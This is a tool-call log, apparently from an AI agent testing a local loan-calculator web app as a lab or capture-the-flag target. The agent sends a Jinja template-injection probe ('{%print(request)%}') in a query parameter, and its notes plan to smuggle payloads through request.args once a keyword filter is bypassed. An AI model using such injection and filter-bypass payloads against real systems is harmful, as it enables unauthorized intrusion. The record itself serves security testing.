# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: probe_request_keyword_filter
- **Call ID**: 3JD2oQU32UgaUBObzTGtqPQR5yC

## Parameters

Parameter generation took **26.08s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "probe_request_keyword_filter",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%print(request)%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "yes"
  },
  "call_expectations": "~3s, if 'not a number' then request passes filter (accessible, can use request.args for payload smuggling); if 'forbidden characters' then request keyword is blacklisted; if 500 then something else"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print(request)%}&payment=212.47&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (324 bytes):
GET /total_loan_payments?principal=%7B%25print%28request%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 196ns, connect: 161.309µs, server: 4.507177ms, total: 5.603859ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 48)
[info] request packet [size:324] saved to /home/djx/yakit-projects/temp/http-request-3454927309.txt
[info] response packet [size:302] saved to /home/djx/yakit-projects/temp/http-response-1135909189.txt
[info] response packet (302 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 02:52:05 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.
``````````

## STDERR

(empty)
